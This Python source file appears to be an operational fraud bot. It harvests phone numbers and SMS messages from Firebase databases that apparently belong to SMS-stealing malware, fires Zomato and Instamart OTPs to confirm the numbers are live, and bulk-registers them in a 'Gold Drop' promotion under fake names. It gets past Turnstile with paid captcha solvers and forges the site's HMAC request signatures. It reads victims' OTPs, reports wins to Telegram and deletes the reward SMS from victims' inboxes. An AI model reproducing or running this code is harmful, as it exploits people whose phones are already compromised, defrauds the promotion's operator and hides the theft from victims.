def solve_turnstile():
    """Return (token, user_agent) using the configured solver(s).

    auto      -> NoCaptchaAI -> SurSolver pool -> 2captcha.
    nocaptcha -> NoCaptchaAI only.
    sursolver -> SurSolver pool only.
    2captcha  -> 2captcha only.
    """
    global LAST_SOLVER_PROVIDER
    LAST_SOLVER_PROVIDER = None
    mode = get_solver_mode()
    if mode not in ("auto", "nocaptcha", "sursolver", "2captcha"):
        log("Unknown SOLVER_MODE %r; using auto" % mode, "ERROR")
        mode = "auto"

    if mode in ("auto", "nocaptcha"):
        result = solve_with_nocaptcha()
        if result:
            return result
        if mode == "nocaptcha":
            raise RuntimeError("NoCaptchaAI failed and SOLVER_MODE=nocaptcha")
        log("NoCaptchaAI unavailable; trying SurSolver")

    if mode in ("auto", "sursolver"):
        result = solve_with_sursolver()
        if result:
            return result
        if mode == "sursolver":
            raise RuntimeError("SurSolver pool exhausted and SOLVER_MODE=sursolver")
        log("SurSolver pool unavailable; falling back to 2captcha")

    if not TWOCAPTCHA_KEY:
        raise RuntimeError("TWOCAPTCHA_KEY is not set in .env or environment")
    return solve_with_2captcha()


def is_token_error(error):
    text = str(error).lower()
    return "messageid': 'token'" in text or "messageid: token" in text or "security check" in text


def save_settings(settings):
    with open(SETTINGS_FILE, "w", encoding="utf-8") as handle:
        json.dump(settings, handle, indent=2)


def load_instances():
    if not os.path.exists(INSTANCES_FILE):
        return []
    try:
        with open(INSTANCES_FILE, "r", encoding="utf-8") as handle:
            data = json.load(handle)
            return data if isinstance(data, list) else []
    except Exception:
        return []


def save_instances(data):
    with open(INSTANCES_FILE, "w", encoding="utf-8") as handle:
        json.dump(data, handle)


hits = load_hits()


# ─── Gold Drop API ──────────────────────────────────────────────────────────

def gold_decode(response):
    """All Gold Drop API responses are wrapped: {"resp": "<base64 JSON>"}."""
    try:
        raw = response.json()
        if "resp" in raw:
            return json.loads(base64.b64decode(raw["resp"]).decode("utf-8"))
        return raw
    except Exception:
        return None


def gold_sign(payload, data_key):
    """Verified signing scheme, byte-exact against live prefetch + captured requests.

    key = dataKey[4:18]
    msg = b64(ts) + "." + b64(json(payload with t))
    W   = base64( hex(HMAC_SHA256(key, msg)) )   # base64 of hex chars, not raw digest
    sig = str(S) + str(v) + W[:v] + noise + W[v:]
    data = b64(ts) + "." + b64(json) + "." + sig
    """
    hmac_key = data_key[4:18]
    ts = int(time.time() * 1000)
    signed_payload = dict(payload)
    signed_payload["t"] = ts
    pj = json.dumps(signed_payload, separators=(",", ":"))
    ts_b64 = base64.b64encode(str(ts).encode()).decode()
    p_b64 = base64.b64encode(pj.encode()).decode()
    msg = ts_b64 + "." + p_b64
    hmac_hex = hmac.new(hmac_key.encode(), msg.encode(), hashlib.sha256).hexdigest()
    W = base64.b64encode(hmac_hex.encode()).decode()
    v = random.randint(1, 6)
    S = random.randint(2, 8)
    noise = "".join(random.choice(SIGN_ALPHABET) for _ in range(S))
    sig = str(S) + str(v) + W[:v] + noise + W[v:]
    return ts, ts_b64 + "." + p_b64 + "." + sig


def gold_verify_signature(data_field, data_key):
    """Offline self-check: parse a data field and recompute its signature."""
    try:
        ts_b64, p_b64, sig = data_field.split(".")
        S, v = int(sig[0]), int(sig[1])
        W = sig[2:2 + v] + sig[2 + v + S:]
        msg = ts_b64 + "." + p_b64
        hex_expected = hmac.new(data_key[4:18].encode(), msg.encode(), hashlib.sha256).hexdigest()
        W_expected = base64.b64encode(hex_expected.encode()).decode()
        return W == W_expected
    except Exception:
        return False


def gold_session(proxies=None):
    s = requests.Session()
    if proxies:
        s.proxies.update(proxies)
    s.verify = get_setting("ssl_verify", bool)
    s.headers.update({
        "user-agent": UA,
        "accept": "application/json",
        "origin": GOLD_BASE,
    })
    return s


def gold_create_session(proxies=None):
    """POST /api/users -> fresh userKey + dataKey. Empty ipInfo is accepted."""
    s = gold_session(proxies)
    r = s.post("%s/api/users" % GOLD_BASE, json=IP_INFO_PAYLOAD, timeout=20)
    d = gold_decode(r)
    if not d or d.get("statusCode") != 200 or "userKey" not in d or "dataKey" not in d:
        raise RuntimeError("Create user failed: %r" % (d,))
    user_key = d["userKey"]
    data_key = d["dataKey"]
    s.cookies.set("gold-drop-id", str(user_key), domain="golddropgolddhamaka.com")
    return s, user_key, data_key


def gold_get_start(session, user_key):
    r = session.post(
        "%s/api/users/get-start/%s" % (GOLD_BASE, user_key),
        data="",
        headers={"content-type": "application/json", "referer": GOLD_BASE + "/"},
        timeout=20,
    )
    d = gold_decode(r)
    if not d or d.get("statusCode") != 200:
        raise RuntimeError("get-start failed: %r" % (d,))
    return d


def gold_register(session, user_key, data_key, phone, name, email, pincode, token=None, ua=None):
    """Multipart register. Signature covers seven text fields incl. Turnstile token."""
    if ua:
        session.headers.update({"user-agent": ua})
    payload = {
        "name": name,
        "mobile": phone,
        "email": email,
        "pincode": pincode,
        "code": BATCH_CODE,
        "terms_accepted": "1",
        "userKey": str(user_key),
        "token": token or "",
    }
    ts, data_field = gold_sign(payload, data_key)
    r = session.post(
        "%s/api/users/register/%s?t=%s" % (GOLD_BASE, user_key, ts),
        data={"data": data_field},
        files={"img": ("photo.jpg", TINY_JPEG, "image/jpeg")},
        headers={"origin": GOLD_BASE, "referer": GOLD_BASE + "/register"},
        timeout=30,
    )
    d = gold_decode(r)
    if not d or d.get("statusCode") != 200:
        raise RuntimeError("Registration failed: %r" % (d,))
    return d


def gold_verify(session, user_key, data_key, otp):
    """JSON POST (not form-encoded) -> decoded response with win_type / reward."""
    ts, data_field = gold_sign({"otp": otp, "userKey": str(user_key)}, data_key)
    r = session.post(
        "%s/api/users/verify-otp/%s?t=%s" % (GOLD_BASE, user_key, ts),
        json={"data": data_field},
        headers={
            "content-type": "application/json",
            "accept": "application/json",
            "origin": GOLD_BASE,
            "referer": GOLD_BASE + "/otp",
        },
        timeout=30,
    )
    d = gold_decode(r)
    if not d or d.get("statusCode") != 200:
        raise RuntimeError("OTP verification failed: %r" % (d,))
    return d


def classify_win(decoded):
    """Winner if win_type exists and is not 'none'. Reward shape is not assumed."""
    win_type = decoded.get("win_type")
    return ((win_type is not None and str(win_type).strip().lower() != "none")
            or decoded.get("reward") is not None)


USED_TODAY_MARKERS = (
    "try again tomorrow",
    "same number",
    "participation",
    "already participated",
    "already registered",
    "already completed",
    "already used",
)


def is_used_today_error(error):
    """True for 'already used today' or 'OTP limit exhausted' responses."""
    text = str(error).lower()
    if any(marker in text for marker in USED_TODAY_MARKERS):
        return True
    return ("otp limit" in text and "exhausted" in text) or "otp limit for today" in text


def mark_number_used_today(phone):
    with USED_NUMBERS_LOCK:
        USED_NUMBERS[str(phone)] = today_key()


def is_number_used_today(phone):
    with USED_NUMBERS_LOCK:
        return USED_NUMBERS.get(str(phone)) == today_key()


def clear_used_numbers():
    with USED_NUMBERS_LOCK:
        USED_NUMBERS.clear()


def is_pincode_error(error):
    """True when the server rejects the pincode field ('messageId': 'pincode')."""
    text = str(error).lower()
    return "messageid" in text and "pincode" in text


CONNECTION_ERROR_MARKERS = (
    "proxyerror",
    "unable to connect to proxy",
    "tunnel connection failed",
    "gateway time-out",
    "gateway timeout",
    "httpsconnectionpool",
    "max retries exceeded",
    "connectionerror",
    "connection aborted",
    "connection reset",
)


def is_connection_error(error):
    """Proxy/network failures are routine — log them, never alert Telegram."""
    text = str(error).lower()
    return any(marker in text for marker in CONNECTION_ERROR_MARKERS)


# ─── Firebase Functions ─────────────────────────────────────────────────────

_PHONE_PATTERNS = [
    re.compile(r'(?:Jio|JIO|Airtel|AIRTEL|Vi|VI|Vodafone|BSNL)\s+(?:Number|No\.?|Num)\s*[:\-]\s*([6-9][0-9]{9})', re.IGNORECASE),
    re.compile(r'(?:your\s+)?(?:mobile|mob\.?|phone|contact)\s+(?:no\.?|number|num)\s*[:\-]\s*(?:\+?91[-\s]?)([6-9][0-9]{9})', re.IGNORECASE),
    re.compile(r'Number\s*[:\-]\s*([6-9][0-9]{9})', re.IGNORECASE),
    re.compile(r'(\+91[-\s]?[6-9][0-9]{9})'),
    re.compile(r'(?:\b91)([6-9][0-9]{9})\b'),
    re.compile(r'(?:^|\s|:)([6-9][0-9]{9})(?:\s|$|\.)'),
]


def fetch_firebase(url, timeout=10):
    try:
        r = requests.get(url, timeout=timeout)
        if r.status_code == 200:
            return r.json()
    except Exception:
        pass
    return None


def fetch_clients(db_url):
    return fetch_firebase("%s/clients.json" % db_url.rstrip("/")) or {}


def fetch_messages(db_url, device_id, limit=150):
    return fetch_firebase(
        '%s/messages/%s.json?orderBy="$key"&limitToLast=%d'
        % (db_url.rstrip("/"), device_id, limit)
    ) or {}


def delete_firebase_message(db_url, device_id, msg_key):
    """Delete one message node from the Firebase inbox. Direct connection, no proxy."""
    url = "%s/messages/%s/%s.json" % (db_url.rstrip("/"), device_id, str(msg_key))
    try:
        r = requests.delete(url, timeout=15)
        return r.status_code == 200
    except Exception as exc:
        log("Message delete error: %s" % exc, "ERROR")
        return False


def message_text(msg):
    return str(msg.get("message", "") or msg.get("body", "") or msg.get("text", "") or "")


def message_sender(msg):
    return str(msg.get("sender", "") or msg.get("from", "") or "")


def is_bigcity_message(msg):
    return (BIGCITY_SMS_PATTERN in message_sender(msg).upper()
            or "Team BigCity" in message_text(msg)
            or "Team Big City" in message_text(msg))


def parse_message_date(msg, key):
    """Return a date for a Firebase message, from dateTime or the epoch-ms key."""
    raw = str(msg.get("dateTime", "") or "").strip()
    if raw:
        head = raw.split("|", 1)[0].strip()
        for fmt in ("%d-%m-%Y", "%d/%m/%Y", "%Y-%m-%d"):
            try:
                return datetime.strptime(head, fmt).date()
            except ValueError:
                pass
    try:
        return datetime.fromtimestamp(int(key) / 1000.0, IST).date()
    except Exception:
        return None


def bigcity_count_today(db_url, device_id):
    """Count BigCity messages dated today (IST). Evaluated at device visit, so
    the count resets automatically when the calendar date rolls over at 00:00."""
    today = datetime.now(IST).date()
    count = 0
    for key, msg in fetch_messages(db_url, device_id).items():
        if not isinstance(msg, dict) or not is_bigcity_message(msg):
            continue
        if parse_message_date(msg, key) == today:
            count += 1
    return count


def extract_phone_from_device(device_data):
    raw = device_data.get("mobNo", "")
    if not raw or str(raw) in ("", "-", "None"):
        sims = device_data.get("sims")
        if sims and isinstance(sims, dict):
            sims = list(sims.values())
        if sims and isinstance(sims, list) and sims and isinstance(sims[0], dict):
            raw = sims[0].get("phoneNumber", "")
    if not raw or str(raw) in ("", "-", "None"):
        raw = device_data.get("phoneNumber", "")
    if not raw or str(raw) in ("", "-", "None"):
        return ""
    mobile = str(raw).replace("+91", "").replace(" ", "").replace("-", "").strip()
    if len(mobile) == 10 and mobile.isdigit() and mobile[0] in "6789":
        return mobile
    return ""


def extract_phone_from_sms(text):
    for pattern in _PHONE_PATTERNS:
        m = pattern.search(text)
        if m and m.group(1):
            digits = re.sub(r"[^0-9]", "", m.group(1))
            if len(digits) == 10 and digits[0] in "6789":
                return digits
            if len(digits) == 12 and digits.startswith("91") and digits[2] in "6789":
                return digits[2:]
    return None


def extract_phones_from_messages(db_url, device_id):
    phones = set()
    for _, msg in fetch_messages(db_url, device_id).items():
        if not isinstance(msg, dict):
            continue
        phone = extract_phone_from_sms(message_text(msg))
        if phone:
            phones.add(phone)
    return list(phones)


def get_last_message_key(db_url, device_id):
    data = fetch_firebase(
        '%s/messages/%s.json?orderBy="$key"&limitToLast=1'
        % (db_url.rstrip("/"), device_id)
    )
    if isinstance(data, dict) and data:
        return list(data.keys())[-1]
    return ""


def poll_firebase_for_otp(db_url, device_id, sender_pattern, timeout, interval, last_key=None):
    if last_key is None:
        last_key = get_last_message_key(db_url, device_id)
    start = time.time()
    while time.time() - start < timeout:
        time.sleep(interval)
        try:
            data = fetch_messages(db_url, device_id, 20)
            for msg_key, msg in data.items():
                if msg_key <= last_key or not isinstance(msg, dict):
                    continue
                if sender_pattern in message_sender(msg).upper() or "Team BigCity" in message_text(msg):
                    otp_match = re.search(r"\b(\d{6})\b", message_text(msg))
                    if otp_match:
                        return otp_match.group(1)
        except Exception:
            pass
    return None


def watch_reward_sms(db_url, device_id, after_key, hit, seconds=None):
    """Watch for the reward SMS, save + alert it, then remove it from the inbox."""
    if seconds is None:
        seconds = get_setting("reward_watch_seconds", int)
    deadline = time.time() + seconds
    seen = set()
    while time.time() < deadline:
        time.sleep(get_setting("bigcity_poll_interval", int))
        try:
            for msg_key, msg in fetch_messages(db_url, device_id, 20).items():
                if msg_key <= after_key or msg_key in seen or not isinstance(msg, dict):
                    continue
                if is_bigcity_message(msg):
                    seen.add(msg_key)
                    text = message_text(msg)
                    text_lower = text.lower()
                    if "otp" in text_lower and "register" in text_lower:
                        continue  # the OTP SMS itself, not the reward notice
                    log("  Reward SMS: %s" % text, "HIT")
                    attach_reward_sms(hit, text, msg_key)
                    delivered = send_telegram_alert(
                        "📩 <b>GOLD DROP REWARD SMS</b>\n"
                        "📟 Device: <code>%s</code>\n"
                        "💬 <pre>%s</pre>" % (html.escape(device_id), html.escape(text))
                    )
                    if delivered:
                        if get_setting("delete_reward_sms", bool):
                            if delete_firebase_message(db_url, device_id, msg_key):
                                log("  Reward SMS deleted from Firebase (key %s)" % msg_key, "HIT")
                            else:
                                log("  Reward SMS deletion failed (key %s)" % msg_key, "ERROR")
                        else:
                            log("  Reward SMS kept in inbox (delete disabled)")
                    else:
                        log("  Reward SMS kept in inbox: Telegram delivery failed", "ERROR")
        except Exception:
            pass


# ─── Zomato OTP ─────────────────────────────────────────────────────────────

def zomato_send_otp(phone, proxies=None):
    global ZOMATO_LAST_CALL
    with ZOMATO_LOCK:
        elapsed = time.time() - ZOMATO_LAST_CALL
        if elapsed < 3:
            time.sleep(3 - elapsed)
        ZOMATO_LAST_CALL = time.time()

    try:
        session = requests.Session()
        session.verify = get_setting("ssl_verify", bool)
        session.headers.update({
            "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                          "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        })
        csrf = uuid.uuid4().hex
        lc = uuid.uuid4().hex
        payload = {
            "country_id": "1", "number": phone, "type": "initiate",
            "hash": "", "id_token": "", "fb_token": "", "email": "",
            "name": "", "otp": "", "csrf_token": csrf, "lc": lc,
            "verification_type": "sms", "message_uuid": "", "theme": "",
        }
        r = session.post(
            "https://accounts.zomato.com/login/phone",
            files={k: (None, str(v)) for k, v in payload.items()},
            headers={
                "x-zomato-csrft": "",
                "origin": "https://accounts.zomato.com",
                "referer": "https://accounts.zomato.com/zoauth/login?login_challenge=%s" % lc,
            },
            proxies=proxies,
            timeout=12,
        )
        result = r.json()
        if result.get("status"):
            return True
        log("  Zomato rejected %s: %s" % (phone, result.get("message", "Unknown")))
        return False
    except Exception as exc:
        log("Zomato OTP error for %s: %s" % (phone, exc), "ERROR")
        return False


def poll_for_zomato_otp(db_url, device_id, timeout=20, interval=3, last_key=None):
    if last_key is None:
        last_key = get_last_message_key(db_url, device_id)
    start = time.time()
    while time.time() - start < timeout:
        time.sleep(interval)
        try:
            for msg_key, msg in fetch_messages(db_url, device_id, 20).items():
                if msg_key <= last_key or not isinstance(msg, dict):
                    continue
                text = message_text(msg).lower()
                sender = message_sender(msg).lower()
                is_zomato = any(kw in text for kw in ("zomato", "eternal"))
                is_zomato = is_zomato or any(kw in sender for kw in ("zomato", "zm-", "eternal"))
                if is_zomato or ("verification" in text and "otp" in text):
                    return True
        except Exception:
            pass
    return False


# ─── Gold Drop Flow ─────────────────────────────────────────────────────────

def run_gold_flow(phone, db_url, device_id, poll_otp_fn, proxies=None, baseline_key=""):
    """One registration attempt. Returns (True, decoded_response) or (False, {'error': ...})."""
    s = None
    pincode = None
    stage = "create_session"
    try:
        s, user_key, data_key = gold_create_session(proxies)
        stage = "get_start"
        gold_get_start(s, user_key)
        name = random_name()
        email = random_email()
        pincode = next_pincode()
        log("  [%s] Registering: %s / %s / %s" % (phone, name, pincode, user_key))

        # One Turnstile token per registration attempt (single-use, fresh).
        stage = "token"
        token, solver_ua = solve_turnstile()
        stage = "register"
        gold_register(s, user_key, data_key, phone, name, email, pincode, token, ua=solver_ua)
        log("  [%s] OTP sent. Waiting for BigCity SMS..." % phone)

        stage = "otp_wait"
        otp = poll_otp_fn(get_setting("bigcity_sms_pattern", str),
                          get_setting("bigcity_otp_timeout", int),
                          get_setting("bigcity_poll_interval", int), baseline_key)
        if not otp:
            return False, {"error": "BigCity OTP not received in time", "stage": stage, "pincode": pincode}
        log("  [%s] BigCity OTP: %s" % (phone, otp))

        stage = "verify"
        decoded = gold_verify(s, user_key, data_key, otp)
        return True, {
            "decoded": decoded,
            "user_key": user_key,
            "otp": otp,
            "name": name,
            "email": email,
            "pincode": pincode,
        }
    except Exception as exc:
        return False, {"error": str(exc), "stage": stage, "pincode": pincode}
    finally:
        if s is not None:
            try:
                s.close()
            except Exception:
                pass


def report_win(decoded, phone, device_id, db_url, meta, baseline_key):
    """Save and alert with the ENTIRE decoded response. No reward field is assumed."""
    win_type = decoded.get("win_type")
    reward = decoded.get("reward")
    hit = {
        "campaign": "gold-drop",
        "phone": phone,
        "device_id": device_id,
        "firebase_url": db_url,
        "user_key": meta.get("user_key"),
        "name": meta.get("name"),
        "email": meta.get("email"),
        "pincode": meta.get("pincode"),
        "win_type": win_type,
        "reward": reward,
        "full_response": decoded,
        "timestamp": datetime.now(IST).isoformat(),
    }
    save_hit(hit)
    pretty = json.dumps(decoded, indent=2, ensure_ascii=False)
    alert = (
        "🏆 <b>GOLD DROP WIN!</b>\n"
        "📱 Phone: <code>%s</code>\n"
        "🎁 win_type: <code>%s</code>\n"
        "📟 Device: <code>%s</code>\n"
        "🔗 Firebase: <code>%s</code>\n"
        "📦 <b>FULL RESPONSE</b>:\n<pre>%s</pre>"
        % (phone, html.escape(str(win_type)), html.escape(device_id),
           html.escape(db_url), html.escape(pretty))
    )
    send_telegram_alert(alert)
    threading.Thread(
        target=watch_reward_sms,
        args=(db_url, device_id, baseline_key, hit),
        daemon=True,
    ).start()


# ─── Instamart fallback (only when Zomato rejects / errors) ────────────────

INSTAMART_SIGNIN_URL = "https://instamart.in/api/instamart/auth/signin-check"
INSTAMART_SEND_URL = "https://instamart.in/api/instamart/auth/send-otp"
INSTAMART_MATCHERS = {
    "signin": "cfa8f8egbg8gee88ggddef9",
    "send": "ed8ee8egbg8gee8dddgc98e",
}
INSTAMART_BUILD_VERSION = "2.393.0"
INSTAMART_UA = ("Mozilla/5.0 (Linux; Android 16; Pixel 10) AppleWebKit/537.36 "
                "(KHTML, like Gecko) Chrome/157.0.0.0 Mobile Safari/537.36")
# Observed live sender: VM-SWIGGY-S, "This is a Swiggy login OTP... Your OTP 176024..."
INSTAMART_SENDER_KEYWORDS = ("INSTAMART", "SWIGGY-S", "IMART")
INSTAMART_TEXT_KEYWORDS = ("instamart", "swiggy login")
INSTAMART_LOCK = threading.Lock()
INSTAMART_LAST_CALL = 0


def instamart_send_otp(phone, proxies=None):
    """Two-call Instamart OTP flow, verified live against 9382771876."""
    global INSTAMART_LAST_CALL
    with INSTAMART_LOCK:
        elapsed = time.time() - INSTAMART_LAST_CALL
        if elapsed < 3:
            time.sleep(3 - elapsed)
        INSTAMART_LAST_CALL = time.time()

    device_id = str(uuid.uuid4())
    headers = {
        "content-type": "application/json",
        "x-build-version": INSTAMART_BUILD_VERSION,
        "x-device-id": device_id,
        "user-agent": INSTAMART_UA,
        "accept": "*/*",
        "origin": "https://instamart.in",
        "referer": "https://instamart.in/auth",
    }
    s = requests.Session()
    if proxies:
        s.proxies.update(proxies)
    s.verify = get_setting("ssl_verify", bool)
    try:
        for url, matcher in ((INSTAMART_SIGNIN_URL, INSTAMART_MATCHERS["signin"]),
                             (INSTAMART_SEND_URL, INSTAMART_MATCHERS["send"])):
            h = dict(headers)
            h["matcher"] = matcher
            r = s.post(url, json={"data": {"mobile": phone}}, headers=h, timeout=20)
            data = (r.json() or {}).get("data") or {}
            if r.status_code != 200 or data.get("statusCode") != 0:
                log("  Instamart %s failed: HTTP %s %s"
                    % (url.rsplit("/", 1)[-1], r.status_code, str(data)[:200]), "ERROR")
                return False
        return True
    except Exception as exc:
        log("Instamart OTP error for %s: %s" % (phone, exc), "ERROR")
        return False
    finally:
        s.close()


def is_instamart_message(msg):
    sender = message_sender(msg).upper()
    text = message_text(msg).lower()
    if any(kw in sender for kw in INSTAMART_SENDER_KEYWORDS):
        return True
    return any(kw in text for kw in INSTAMART_TEXT_KEYWORDS)


def poll_for_instamart_otp(db_url, device_id, timeout=20, interval=3, last_key=None):
    """Confirm the fallback OTP actually landed on the device."""
    if last_key is None:
        last_key = get_last_message_key(db_url, device_id)
    start = time.time()
    while time.time() - start < timeout:
        time.sleep(interval)
        try:
            for msg_key, msg in fetch_messages(db_url, device_id, 20).items():
                if msg_key <= last_key or not isinstance(msg, dict):
                    continue
                if is_instamart_message(msg) and re.search(r"\b\d{6}\b", message_text(msg)):
                    return True
        except Exception:
            pass
    return False


# ─── Main Worker ────────────────────────────────────────────────────────────

def firebase_worker(instance_id, start_idx, end_idx):
    RUNNING_FLAGS[instance_id] = True
    log("[*] Inst %s started: links %s-%s" % (instance_id, start_idx, end_idx))

    while RUNNING_FLAGS.get(instance_id, False):
        try:
            with TOKEN_LOCK:
                used_now, budget = TOKENS_USED, get_setting("token_budget", int)
            log("[*] Inst %s token budget: %d/%d used (~$%.3f spent, ~$%.3f left)"
                % (instance_id, used_now, budget, used_now * 0.00145,
                   max(0, budget - used_now) * 0.00145))

            # Reload each cycle so a proxy saved in the dashboard takes effect.
            # A Railway env var overrides the file when one is configured.
            proxy = get_proxy()
            proxy_dict = {"http": proxy, "https": proxy} if proxy else None

            links = load_firebase_links()
            if not links:
                time.sleep(10)
                continue

            actual_end = min(end_idx, len(links) - 1)
            if start_idx > actual_end:
                time.sleep(10)
                continue

            for idx in range(start_idx, actual_end + 1):
                if not RUNNING_FLAGS.get(instance_id, False):
                    break

                db_url = links[idx].strip().rstrip("/")
                log("[*] Inst %s Scanning: %s" % (instance_id, db_url.split("//")[-1]))

                clients = fetch_clients(db_url)
                if not clients:
                    continue

                for device_id, device_data in clients.items():
                    if not RUNNING_FLAGS.get(instance_id, False):
                        break
                    if not device_data or not isinstance(device_data, dict):
                        continue
                    if not device_data.get("status"):
                        continue

                    # Device-level skips, evaluated with today's IST date at visit.
                    bigcity_today = bigcity_count_today(db_url, device_id)
                    bigcity_limit = get_setting("bigcity_daily_limit", int)
                    if bigcity_today >= bigcity_limit:
                        log("  [%s] %d BigCity SMS dated today (limit %d) - skipping device"
                            % (device_id[:12], bigcity_today, bigcity_limit))
                        continue
                    if get_setting("mark_devices", bool) and device_marked_today(device_id):
                        log("  [%s] Already used today (marker) - skipping device"
                            % device_id[:12])
                        continue

                    numbers = []
                    primary = extract_phone_from_device(device_data)
                    if primary:
                        numbers.append(primary)
                    for phone in extract_phones_from_messages(db_url, device_id):
                        if phone not in numbers:
                            numbers.append(phone)
                    if not numbers:
                        continue

                    for phone in numbers:
                        if not RUNNING_FLAGS.get(instance_id, False):
                            break
                        if is_number_used_today(phone):
                            log("    [~] Already used today (cache), skipping: %s" % phone)
                            continue
                        with CLAIMED_LOCK:
                            if phone in CLAIMED_NUMBERS:
                                log("    [~] Claimed by another instance, skipping: %s" % phone)
                                continue
                            CLAIMED_NUMBERS.add(phone)

                        # Capture the inbox watermark before triggering Zomato.
                        zomato_baseline = get_last_message_key(db_url, device_id)
                        log("[*] Inst %s Checking: %s | Device: %s"
                            % (instance_id, phone, device_id[:12]))

                        zomato_enabled = get_setting("zomato_enabled", bool)
                        fallback_enabled = get_setting("instamart_fallback", bool)
                        if not zomato_enabled:
                            log("    [-] Zomato disabled; using Instamart")
                            if not instamart_send_otp(phone, proxies=proxy_dict):
                                log("    [-] Instamart also failed")
                                release_claim(phone)
                                continue
                            if not poll_for_instamart_otp(
                                    db_url, device_id,
                                    timeout=get_setting("instamart_otp_timeout", int),
                                    interval=get_setting("instamart_poll_interval", int),
                                    last_key=zomato_baseline):
                                log("    [-] Instamart OTP not received on device")
                                release_claim(phone)
                                continue
                        elif not zomato_send_otp(phone, proxies=proxy_dict):
                            # Fallback only when Zomato rejected the number or errored.
                            # A missing Zomato OTP after a successful send is NOT a fallback case.
                            if not fallback_enabled:
                                log("    [-] Zomato rejected/errored; fallback disabled")
                                release_claim(phone)
                                continue
                            log("    [-] Zomato rejected/errored; trying Instamart fallback")
                            if not instamart_send_otp(phone, proxies=proxy_dict):
                                log("    [-] Instamart fallback also failed")
                                release_claim(phone)
                                continue
                            if not poll_for_instamart_otp(
                                    db_url, device_id,
                                    timeout=get_setting("instamart_otp_timeout", int),
                                    interval=get_setting("instamart_poll_interval", int),
                                    last_key=zomato_baseline):
                                log("    [-] Instamart OTP not received on device")
                                release_claim(phone)
                                continue
                        elif not poll_for_zomato_otp(
                                db_url, device_id,
                                timeout=get_setting("zomato_otp_timeout", int),
                                interval=get_setting("zomato_poll_interval", int),
                                last_key=zomato_baseline):
                            log("    [-] Zomato OTP not received on device; skipping")
                            release_claim(phone)
                            continue

                        log("    [+] Active number confirmed. Starting Gold Drop flow.")

                        def poll_bigcity(pattern, timeout, interval, l_key,
                                         _fb=db_url, _dev=device_id):
                            return poll_firebase_for_otp(_fb, _dev, pattern,
                                                         timeout, interval, last_key=l_key)

                        # Up to 3 attempts per number (campaign daily limit), fresh session and OTP each time.
                        attempts_per_number = get_setting("attempts_per_number", int)
                        for attempt in range(1, attempts_per_number + 1):
                            if not RUNNING_FLAGS.get(instance_id, False):
                                break
                            # Baselines are taken per attempt so an OTP from a previous
                            # attempt is never mistaken for the current one.
                            baseline = get_last_message_key(db_url, device_id)
                            log("    [*] Attempt %d/%d for %s" % (attempt, attempts_per_number, phone))
                            record_attempt()

                            # Retry transport failures in place so a proxy timeout
                            # does not consume an attempt. Only before the token stage —
                            # after a token is bought, a retry would cost another solve.
                            net_tries = 0
                            while True:
                                ok, result = run_gold_flow(
                                    phone, db_url, device_id, poll_bigcity,
                                    proxies=proxy_dict, baseline_key=baseline,
                                )
                                if ok:
                                    break
                                err = str(result.get("error", ""))
                                stage = result.get("stage", "")
                                if (is_connection_error(err)
                                        and stage in ("create_session", "get_start")
                                        and net_tries < get_setting("network_retries", int)
                                        and RUNNING_FLAGS.get(instance_id, False)):
                                    net_tries += 1
                                    delay = NETWORK_BACKOFF[min(net_tries - 1, len(NETWORK_BACKOFF) - 1)]
                                    log("    [~] Network retry %d/%d for attempt %d in %ds: %s"
                                        % (net_tries, get_setting("network_retries", int), attempt,
                                           delay, err[:120]), "ERROR")
                                    time.sleep(delay)
                                    continue
                                break

                            if ok:
                                decoded = result["decoded"]
                                if classify_win(decoded):
                                    record_outcome("win")
                                    log("    [%s] WIN win_type=%s" % (phone, decoded.get("win_type")), "WIN")
                                    report_win(decoded, phone, device_id, db_url, result, baseline)
                                    break  # no further attempts needed after a win
                                else:
                                    record_outcome("none")
                                    log("    [%s] No reward (win_type=%s)"
                                        % (phone, decoded.get("win_type")), "NOREWARD")
                            else:
                                error = result.get("error", "Unknown error")
                                error_lower = error.lower()
                                # Stop this number immediately, at whichever attempt
                                # the participation response appears; no TG alert.
                                already = is_used_today_error(error)
                                pincode_error = is_pincode_error(error)
                                if pincode_error:
                                    bad_pin = result.get("pincode")
                                    reject_pincode(bad_pin)
                                    log("    [!] Pincode %s rejected by server; removed from pool"
                                        % bad_pin, "ERROR")
                                token_error = is_token_error(error)
                                routine = (
                                    pincode_error
                                    or token_error
                                    or is_connection_error(error)
                                    or any(kw in error_lower for kw in (
                                        "otp not received in time",
                                        "otp verification failed",
                                        "otp limit",
                                        "read timed out",
                                        "timed out",
                                        "connection pool",
                                        "connectionerror",
                                    ))
                                )
                                if already:
                                    mark_number_used_today(phone)
                                    marked = get_setting("mark_devices", bool)
                                    if marked:
                                        mark_device_used_today(device_id)
                                    log("    [~] Number already used today / OTP limit reached, skipping: %s%s"
                                        % (phone, " | device marked for today" if marked else ""))
                                    break  # stop attempts for this number only; other numbers continue
                                if token_error:
                                    # Never burn the remaining tokens on a rejected token.
                                    log("    [~] Turnstile token rejected; stopping this number", "ERROR")
                                    break
                                if routine:
                                    log("    [!] %s" % error, "ERROR")
                                else:
                                    log("    [!] %s" % error, "ERROR")
                                    send_telegram_alert(
                                        "⚠️ <b>GOLD DROP ERROR</b>\n"
                                        "📱 Phone: <code>%s</code>\n"
                                        "❌ %s\n"
                                        "📟 Device: <code>%s</code>"
                                        % (phone, html.escape(error), html.escape(device_id))
                                    )

                        release_claim(phone)

            log("[+] Inst %s cycle complete. Restarting in 10s..." % instance_id)
            time.sleep(10)
        except Exception as exc:
            log("[!] Inst %s Error: %s" % (instance_id, exc), "ERROR")
            time.sleep(10)

    log("[-] Inst %s stopped." % instance_id)
    ACTIVE_THREADS.pop(instance_id, None)


# ─── Dry Run ────────────────────────────────────────────────────────────────

def test_token_flow(phone="8000958285"):
    """One real solve + one register against an already-used number (no SMS)."""
    proxy = get_proxy()
    proxies = {"http": proxy, "https": proxy} if proxy else None
    s, user_key, data_key = gold_create_session(proxies)
    gold_get_start(s, user_key)
    token, solver_ua = solve_turnstile()
    log("Testing register with token for %s" % phone)
    try:
        result = gold_register(s, user_key, data_key, phone,
                               random_name(), random_email(), next_pincode(), token,
                               ua=solver_ua)
        log("REGISTER RESULT: %s" % json.dumps(result, ensure_ascii=False))
    except Exception as exc:
        text = str(exc)
        if is_token_error(text):
            log("TOKEN REJECTED: %s" % text, "ERROR")
        elif is_used_today_error(text):
            log("TOKEN ACCEPTED (server reached participation check): %s" % text, "HIT")
        else:
            log("REGISTER ERROR: %s" % text, "ERROR")
    finally:
        s.close()


def dry_run():
    log("=== DRY RUN (no live site requests) ===")
